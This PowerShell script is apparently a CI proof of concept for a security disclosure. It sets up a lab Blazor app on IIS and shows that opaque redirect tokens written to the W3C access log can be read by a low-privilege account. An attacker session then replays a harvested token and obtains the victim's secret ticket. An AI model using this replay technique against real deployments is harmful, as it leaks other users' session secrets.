Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'
Add-Type -AssemblyName System.Net.Http
Add-Type -AssemblyName System.Web
Import-Module WebAdministration

$root = Join-Path $env:RUNNER_TEMP 'opaque-iis-lab'
$src = Join-Path $root 'src'
$publish = Join-Path $root 'publish'
$logRoot = Join-Path $root 'iislogs'
$readerOut = Join-Path $root 'logreader-output.txt'
$artifact = Join-Path $env:GITHUB_WORKSPACE 'opaque-iis-evidence'
$siteName = 'OpaqueRedirectIisLab'
$poolName = 'OpaqueRedirectIisPool'
$readerName = 'opaqueLogReader'
$readerPasswordPlain = 'Tmp!' + [Guid]::NewGuid().ToString('N') + '9a'
$readerPassword = ConvertTo-SecureString $readerPasswordPlain -AsPlainText -Force

function Sha([string]$value) {
    $bytes = [Text.Encoding]::UTF8.GetBytes($value)
    return ([Convert]::ToHexString([Security.Cryptography.SHA256]::HashData($bytes))).ToLowerInvariant()
}
function New-Client {
    $handler = [System.Net.Http.HttpClientHandler]::new()
    $handler.AllowAutoRedirect = $false
    $handler.CookieContainer = [System.Net.CookieContainer]::new()
    $client = [System.Net.Http.HttpClient]::new($handler)
    return @{ Handler = $handler; Client = $client }
}
function Send-Get($bundle, [string]$url, [bool]$enhanced = $false) {
    $request = [System.Net.Http.HttpRequestMessage]::new([System.Net.Http.HttpMethod]::Get, $url)
    if ($enhanced) { [void]$request.Headers.TryAddWithoutValidation('Accept', 'text/html; blazor-enhanced-nav=on') }
    return $bundle.Client.SendAsync($request).GetAwaiter().GetResult()
}
function Body($response) { return $response.Content.ReadAsStringAsync().GetAwaiter().GetResult() }
function Header($response, [string]$name) {
    $values = $null
    if ($response.Headers.TryGetValues($name, [ref]$values)) { return ($values | Select-Object -First 1) }
    return $null
}

New-Item -ItemType Directory -Force $src, $publish, $logRoot, $artifact | Out-Null
$diagnostic = [ordered]@{ schema = 'msrc.blazor.opaque.iis-log-ingress.diagnostic.v1'; capturedUtc = [DateTimeOffset]::UtcNow.ToString('O'); steps = @() }

try {
    @'
<Project Sdk="Microsoft.NET.Sdk.Web">
  <PropertyGroup>
    <TargetFramework>net11.0</TargetFramework>
    <Nullable>enable</Nullable>
    <ImplicitUsings>enable</ImplicitUsings>
    <BlazorDisableThrowNavigationException>true</BlazorDisableThrowNavigationException>
  </PropertyGroup>
</Project>
'@ | Set-Content -Encoding UTF8 (Join-Path $src 'OpaqueIis.csproj')

    New-Item -ItemType Directory -Force (Join-Path $src 'Components\Pages'), (Join-Path $src 'Components\Layout') | Out-Null
    @'
using System.Collections.Concurrent;
using System.Security.Claims;
using System.Security.Cryptography;
using Microsoft.AspNetCore.Authentication;
using Microsoft.AspNetCore.Authentication.Cookies;
using Microsoft.AspNetCore.Components;
using OpaqueIis.Components;

var builder = WebApplication.CreateBuilder(args);
builder.Services.AddSingleton<SecretStore>();
builder.Services.AddRazorComponents();
builder.Services.AddCascadingAuthenticationState();
builder.Services.AddAntiforgery();
builder.Services.AddAuthentication(CookieAuthenticationDefaults.AuthenticationScheme).AddCookie(o =>
{
    o.Cookie.Name = "opaque-iis-auth";
    o.Cookie.HttpOnly = true;
    o.Cookie.SameSite = SameSiteMode.Lax;
    o.Events.OnRedirectToLogin = ctx => { ctx.Response.StatusCode = 401; return Task.CompletedTask; };
});
builder.Services.AddAuthorization();
builder.Services.Configure<RazorComponentsServiceOptions>(o => o.TemporaryRedirectionUrlValidityDuration = TimeSpan.FromMinutes(10));
var app = builder.Build();
app.UseAuthentication();
app.UseAuthorization();
app.UseAntiforgery();
app.MapGet("/login/{user}", async (string user, HttpContext ctx) =>
{
    if (user is not ("victim-a" or "attacker-b")) return Results.BadRequest();
    var identity = new ClaimsIdentity(new[] { new Claim(ClaimTypes.NameIdentifier, user), new Claim(ClaimTypes.Name, user) }, CookieAuthenticationDefaults.AuthenticationScheme);
    await ctx.SignInAsync(CookieAuthenticationDefaults.AuthenticationScheme, new ClaimsPrincipal(identity));
    return Results.Text("logged:" + user);
});
app.MapGet("/proof/{user}", (string user, SecretStore s) => Results.Json(new { user, sha256 = s.Hash(user) }));
app.MapRazorComponents<App>().RequireAuthorization();
app.Run();

public sealed class SecretStore
{
    private readonly ConcurrentDictionary<string, string> _secrets = new();
    public string Canary(string user) => _secrets.GetOrAdd(user, _ => Convert.ToHexString(RandomNumberGenerator.GetBytes(24)));
    public string Hash(string user) => Convert.ToHexString(SHA256.HashData(System.Text.Encoding.UTF8.GetBytes(Canary(user)))).ToLowerInvariant();
    public string Destination(string user) => $"https://trusted-partner.invalid/continue?subject={Uri.EscapeDataString(user)}&ticket={Canary(user)}";
}
'@ | Set-Content -Encoding UTF8 (Join-Path $src 'Program.cs')

    @'
@using System.Security.Claims
@using Microsoft.AspNetCore.Components
@using Microsoft.AspNetCore.Components.Authorization
@using Microsoft.AspNetCore.Components.Routing
@using OpaqueIis.Components.Layout
'@ | Set-Content -Encoding UTF8 (Join-Path $src 'Components\_Imports.razor')
    @'
<!DOCTYPE html>
<html><head><meta charset="utf-8" /><base href="/" /><title>Opaque IIS lab</title></head><body><Routes /></body></html>
'@ | Set-Content -Encoding UTF8 (Join-Path $src 'Components\App.razor')
    @'
<Router AppAssembly="typeof(Program).Assembly"><Found Context="routeData"><RouteView RouteData="routeData" DefaultLayout="typeof(MainLayout)" /></Found><NotFound><p>not found</p></NotFound></Router>
'@ | Set-Content -Encoding UTF8 (Join-Path $src 'Components\Routes.razor')
    @'
@inherits LayoutComponentBase
@Body
'@ | Set-Content -Encoding UTF8 (Join-Path $src 'Components\Layout\MainLayout.razor')
    @'
@page "/"
<h1>home</h1>
'@ | Set-Content -Encoding UTF8 (Join-Path $src 'Components\Pages\Home.razor')
    @'
@page "/secret-redirect"
@inject NavigationManager Navigation
@inject SecretStore Secrets
@code {
    [CascadingParameter] private Task<AuthenticationState> AuthenticationStateTask { get; set; } = default!;
    protected override async Task OnInitializedAsync()
    {
        var state = await AuthenticationStateTask;
        var user = state.User.FindFirstValue(ClaimTypes.NameIdentifier) ?? throw new InvalidOperationException();
        Navigation.NavigateTo(Secrets.Destination(user));
    }
}
'@ | Set-Content -Encoding UTF8 (Join-Path $src 'Components\Pages\SecretRedirect.razor')

    dotnet publish (Join-Path $src 'OpaqueIis.csproj') -c Release -o $publish --nologo
    $diagnostic.steps += 'published'

    if (Test-Path "IIS:\Sites\$siteName") { Remove-Website $siteName }
    if (Test-Path "IIS:\AppPools\$poolName") { Remove-WebAppPool $poolName }
    New-WebAppPool $poolName | Out-Null
    Set-ItemProperty "IIS:\AppPools\$poolName" -Name managedRuntimeVersion -Value ''
    Set-ItemProperty "IIS:\AppPools\$poolName" -Name processModel.loadUserProfile -Value $true
    New-Website -Name $siteName -Port 8080 -PhysicalPath $publish -ApplicationPool $poolName | Out-Null
    Set-ItemProperty "IIS:\Sites\$siteName" -Name logFile.directory -Value $logRoot
    Set-ItemProperty "IIS:\Sites\$siteName" -Name logFile.logFormat -Value 'W3C'
    $siteId = (Get-Website $siteName).Id
    $flags = [string](Get-ItemProperty "IIS:\Sites\$siteName" -Name logFile.logExtFileFlags).Value
    $diagnostic.steps += 'iis-configured'

    & icacls.exe $publish /inheritance:r | Out-Null
    & icacls.exe $publish /grant:r 'SYSTEM:(OI)(CI)(F)' 'Administrators:(OI)(CI)(F)' 'IIS_IUSRS:(OI)(CI)(RX)' | Out-Null
    if (Get-LocalUser -Name $readerName -ErrorAction SilentlyContinue) { Remove-LocalUser -Name $readerName }
    New-LocalUser -Name $readerName -Password $readerPassword -PasswordNeverExpires -UserMayNotChangePassword | Out-Null
    & icacls.exe $logRoot /grant "$env:COMPUTERNAME\${readerName}:(OI)(CI)(RX)" | Out-Null
    & icacls.exe $root /grant "$env:COMPUTERNAME\${readerName}:(RX)" | Out-Null
    New-Item -ItemType File -Force $readerOut | Out-Null
    & icacls.exe $readerOut /grant "$env:COMPUTERNAME\${readerName}:(M)" | Out-Null
    $diagnostic.steps += 'reader-created'

    & iisreset.exe /restart | Out-Host
    $base = 'http://127.0.0.1:8080'
    $ready = $false
    for ($i = 0; $i -lt 120; $i++) {
        try { $r = Invoke-WebRequest "$base/proof/victim-a" -UseBasicParsing -TimeoutSec 2; if ($r.StatusCode -eq 200) { $ready = $true; break } } catch { Start-Sleep -Milliseconds 500 }
    }
    if (-not $ready) { throw 'IIS application did not become ready' }
    $diagnostic.steps += 'app-ready'

    $victim = New-Client
    $attacker = New-Client
    $anonymous = New-Client
    if ([int](Send-Get $victim "$base/login/victim-a").StatusCode -ne 200) { throw 'victim login failed' }
    if ([int](Send-Get $attacker "$base/login/attacker-b").StatusCode -ne 200) { throw 'attacker login failed' }
    $victimProof = (Body (Send-Get $victim "$base/proof/victim-a")) | ConvertFrom-Json
    $attackerProof = (Body (Send-Get $attacker "$base/proof/attacker-b")) | ConvertFrom-Json
    $anonymousSource = Send-Get $anonymous "$base/secret-redirect" $true
    $victimSource = Send-Get $victim "$base/secret-redirect" $true
    $victimOpaque = Header $victimSource 'blazor-enhanced-nav-redirect-location'
    if ([int]$anonymousSource.StatusCode -ne 401) { throw 'anonymous source should fail' }
    if ([int]$victimSource.StatusCode -ne 200 -or [string]::IsNullOrWhiteSpace($victimOpaque)) { throw 'victim mint failed' }
    $victimRedeem = Send-Get $victim "$base/$victimOpaque"
    $victimLocation = Header $victimRedeem 'Location'
    if ([int]$victimRedeem.StatusCode -ne 302) { throw 'victim redemption failed' }
    $diagnostic.steps += 'victim-redeemed'

    Start-Sleep -Seconds 2
    & iisreset.exe /stop | Out-Host
    Start-Sleep -Seconds 1
    $siteLogDir = Join-Path $logRoot "W3SVC$siteId"
    $latestLog = Get-ChildItem $siteLogDir -Filter '*.log' -File | Sort-Object LastWriteTime -Descending | Select-Object -First 1
    if (-not $latestLog) { throw 'IIS W3C log missing' }

    $readerScript = Join-Path $root 'reader.ps1'
    @"
`$ErrorActionPreference='Stop'
`$lines = Get-Content '$($latestLog.FullName.Replace("'", "''"))'
`$header = (`$lines | Where-Object { `$_ -like '#Fields:*' } | Select-Object -Last 1) -replace '^#Fields:\s*',''
`$fields = `$header -split '\s+'
`$stemIndex = [Array]::IndexOf(`$fields,'cs-uri-stem')
`$queryIndex = [Array]::IndexOf(`$fields,'cs-uri-query')
if (`$stemIndex -lt 0 -or `$queryIndex -lt 0) { throw 'required W3C fields absent' }
`$row = `$lines | Where-Object { `$_ -and -not `$_.StartsWith('#') } | ForEach-Object {
  `$parts = `$_ -split ' '
  if (`$parts.Count -gt [Math]::Max(`$stemIndex,`$queryIndex) -and `$parts[`$stemIndex] -eq '/_framework/opaque-redirect') { `$parts[`$queryIndex] }
} | Select-Object -Last 1
if (-not `$row) { throw 'opaque log row absent' }
Set-Content -Encoding UTF8 '$($readerOut.Replace("'", "''"))' `$row
"@ | Set-Content -Encoding UTF8 $readerScript
    & icacls.exe $readerScript /grant "$env:COMPUTERNAME\${readerName}:(R)" | Out-Null
    $cred = [pscredential]::new("$env:COMPUTERNAME\$readerName", $readerPassword)
    $proc = Start-Process powershell.exe -Credential $cred -ArgumentList '-NoLogo', '-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', $readerScript -Wait -PassThru
    if ($proc.ExitCode -ne 0) { throw "log-reader failed $($proc.ExitCode)" }
    $loggedQuery = (Get-Content $readerOut -Raw).Trim()
    if (-not $loggedQuery.StartsWith('url=')) { throw 'logged query malformed' }
    $loggedOpaque = '_framework/opaque-redirect?' + $loggedQuery
    $loggedTokenHash = Sha $loggedOpaque
    $mintedTokenHash = Sha $victimOpaque
    if ($loggedTokenHash -ne $mintedTokenHash) { throw 'logged token mismatch' }

    $denyProbe = Join-Path $root 'reader-deny.txt'
    $denyScript = Join-Path $root 'reader-deny.ps1'
    New-Item -ItemType File -Force $denyProbe | Out-Null
    & icacls.exe $denyProbe /grant "$env:COMPUTERNAME\${readerName}:(M)" | Out-Null
    @"
try { Get-Content '$($publish.Replace("'", "''"))\OpaqueIis.dll' -TotalCount 1 -ErrorAction Stop | Out-Null; Set-Content '$($denyProbe.Replace("'", "''"))' 'UNEXPECTED_READ' }
catch { Set-Content '$($denyProbe.Replace("'", "''"))' 'ACCESS_DENIED' }
"@ | Set-Content -Encoding UTF8 $denyScript
    & icacls.exe $denyScript /grant "$env:COMPUTERNAME\${readerName}:(R)" | Out-Null
    $proc2 = Start-Process powershell.exe -Credential $cred -ArgumentList '-NoLogo', '-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', $denyScript -Wait -PassThru
    if ($proc2.ExitCode -ne 0) { throw 'reader deny probe failed' }
    $readerAppAccess = (Get-Content $denyProbe -Raw).Trim()
    $diagnostic.steps += 'log-read-under-separate-account'

    & iisreset.exe /start | Out-Host
    $ready = $false
    for ($i = 0; $i -lt 120; $i++) {
        try { $r = Invoke-WebRequest "$base/proof/victim-a" -UseBasicParsing -TimeoutSec 2; if ($r.StatusCode -eq 200) { $ready = $true; break } } catch { Start-Sleep -Milliseconds 500 }
    }
    if (-not $ready) { throw 'IIS application did not restart' }

    $attackerRedeem = Send-Get $attacker "$base/$loggedOpaque"
    $attackerLocation = Header $attackerRedeem 'Location'
    $anonymousRedeem = Send-Get $anonymous "$base/$loggedOpaque"
    $invalidRedeem = Send-Get $attacker "$base/_framework/opaque-redirect?url=invalid"
    $attackerSource = Send-Get $attacker "$base/secret-redirect" $true
    $attackerOpaque = Header $attackerSource 'blazor-enhanced-nav-redirect-location'
    $attackerOwnRedeem = Send-Get $attacker "$base/$attackerOpaque"
    $attackerOwnLocation = Header $attackerOwnRedeem 'Location'

    $victimParams = [System.Web.HttpUtility]::ParseQueryString(([Uri]$victimLocation).Query)
    $attackerParams = [System.Web.HttpUtility]::ParseQueryString(([Uri]$attackerLocation).Query)
    $attackerOwnParams = [System.Web.HttpUtility]::ParseQueryString(([Uri]$attackerOwnLocation).Query)
    $adminMember = Get-LocalGroupMember -Group 'Administrators' -ErrorAction SilentlyContinue | Where-Object Name -eq "$env:COMPUTERNAME\$readerName"
    $usersMember = Get-LocalGroupMember -Group 'Users' -ErrorAction SilentlyContinue | Where-Object Name -eq "$env:COMPUTERNAME\$readerName"

    $evidence = [ordered]@{
        schema = 'msrc.blazor.opaque.iis-log-ingress.v1'
        capturedUtc = [DateTimeOffset]::UtcNow.ToString('O')
        os = [Environment]::OSVersion.VersionString
        runnerImage = $env:ImageOS
        dotnetSdk = (dotnet --version)
        runtimeList = (dotnet --list-runtimes)
        iisVersion = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\InetStp').VersionString
        logFormat = 'W3C'
        logExtFileFlags = $flags
        uriQueryLoggedByDefault = $flags -match 'UriQuery'
        reader = [ordered]@{
            localAccount = $true
            administratorMember = [bool]$adminMember
            usersMember = [bool]$usersMember
            appBinaryRead = $readerAppAccess
            logAclSha256 = Sha ((& icacls.exe $logRoot | Out-String))
            publishAclSha256 = Sha ((& icacls.exe $publish | Out-String))
        }
        victim = [ordered]@{
            sourceStatus = [int]$victimSource.StatusCode
            redeemStatus = [int]$victimRedeem.StatusCode
            opaqueSha256 = $mintedTokenHash
            opaqueLength = $victimOpaque.Length
            targetSubject = $victimParams['subject']
            targetTicketSha256 = Sha $victimParams['ticket']
            proofSha256 = $victimProof.sha256
        }
        naturalIngress = [ordered]@{
            source = 'IIS W3C access log cs-uri-query'
            logFileName = $latestLog.Name
            loggedOpaqueSha256 = $loggedTokenHash
            loggedOpaqueLength = $loggedOpaque.Length
            exactMintMatch = $loggedTokenHash -eq $mintedTokenHash
            rawOpaqueRetained = $false
        }
        attacker = [ordered]@{
            crossUserRedeemStatus = [int]$attackerRedeem.StatusCode
            targetSubject = $attackerParams['subject']
            targetTicketSha256 = Sha $attackerParams['ticket']
            victimProofMatch = (Sha $attackerParams['ticket']) -eq $victimProof.sha256
            attackerProofMismatch = (Sha $attackerParams['ticket']) -ne $attackerProof.sha256
            ownRedeemStatus = [int]$attackerOwnRedeem.StatusCode
            ownTargetSubject = $attackerOwnParams['subject']
            ownTargetTicketSha256 = Sha $attackerOwnParams['ticket']
            ownProofMatch = (Sha $attackerOwnParams['ticket']) -eq $attackerProof.sha256
        }
        controls = [ordered]@{
            anonymousSourceStatus = [int]$anonymousSource.StatusCode
            anonymousRedeemStatus = [int]$anonymousRedeem.StatusCode
            invalidRedeemStatus = [int]$invalidRedeem.StatusCode
            rawCookieRetained = $false
            rawTargetRetained = $false
            rawTokenRetained = $false
        }
    }
    $pass = $evidence.uriQueryLoggedByDefault -and
            -not $evidence.reader.administratorMember -and
            $evidence.reader.usersMember -and
            $evidence.reader.appBinaryRead -eq 'ACCESS_DENIED' -and
            $evidence.victim.sourceStatus -eq 200 -and
            $evidence.victim.redeemStatus -eq 302 -and
            $evidence.naturalIngress.exactMintMatch -and
            $evidence.attacker.crossUserRedeemStatus -eq 302 -and
            $evidence.attacker.targetSubject -eq 'victim-a' -and
            $evidence.attacker.victimProofMatch -and
            $evidence.attacker.attackerProofMismatch -and
            $evidence.attacker.ownRedeemStatus -eq 302 -and
            $evidence.attacker.ownTargetSubject -eq 'attacker-b' -and
            $evidence.attacker.ownProofMatch -and
            $evidence.controls.anonymousSourceStatus -eq 401 -and
            $evidence.controls.anonymousRedeemStatus -eq 401 -and
            $evidence.controls.invalidRedeemStatus -eq 400
    $evidence.result = if ($pass) { 'PASS' } else { 'FAIL' }
    $evidence | ConvertTo-Json -Depth 10 | Set-Content -Encoding UTF8 (Join-Path $artifact 'iis-log-ingress-evidence.json')
    $flags | Set-Content -Encoding UTF8 (Join-Path $artifact 'iis-log-fields.txt')
    (Get-Content $latestLog | Where-Object { $_ -like '#Fields:*' -or ($_ -and -not $_.StartsWith('#') -and $_ -match '/_framework/opaque-redirect') } | ForEach-Object { if ($_ -like '#Fields:*') { $_ } else { $_ -replace 'url=[^ ]+', 'url=[redacted]' } }) | Set-Content -Encoding UTF8 (Join-Path $artifact 'iis-log-redacted.txt')
    (dotnet --info | Out-String) | Set-Content -Encoding UTF8 (Join-Path $artifact 'dotnet-info.txt')
    $diagnostic.steps += 'all-gates-evaluated'
    $diagnostic.result = $evidence.result
    $diagnostic | ConvertTo-Json -Depth 5 | Set-Content -Encoding UTF8 (Join-Path $artifact 'diagnostic.json')
    if (-not $pass) { throw 'security gate failed' }
}
catch {
    $diagnostic.errorType = $_.Exception.GetType().FullName
    $diagnostic.errorMessage = $_.Exception.Message
    $diagnostic | ConvertTo-Json -Depth 5 | Set-Content -Encoding UTF8 (Join-Path $artifact 'diagnostic.json')
    throw
}
finally {
    try { & iisreset.exe /start | Out-Null } catch {}
    try { if (Test-Path "IIS:\Sites\$siteName") { Stop-Website $siteName; Remove-Website $siteName } } catch {}
    try { if (Test-Path "IIS:\AppPools\$poolName") { Remove-WebAppPool $poolName } } catch {}
    try { if (Get-LocalUser -Name $readerName -ErrorAction SilentlyContinue) { Remove-LocalUser -Name $readerName } } catch {}
}
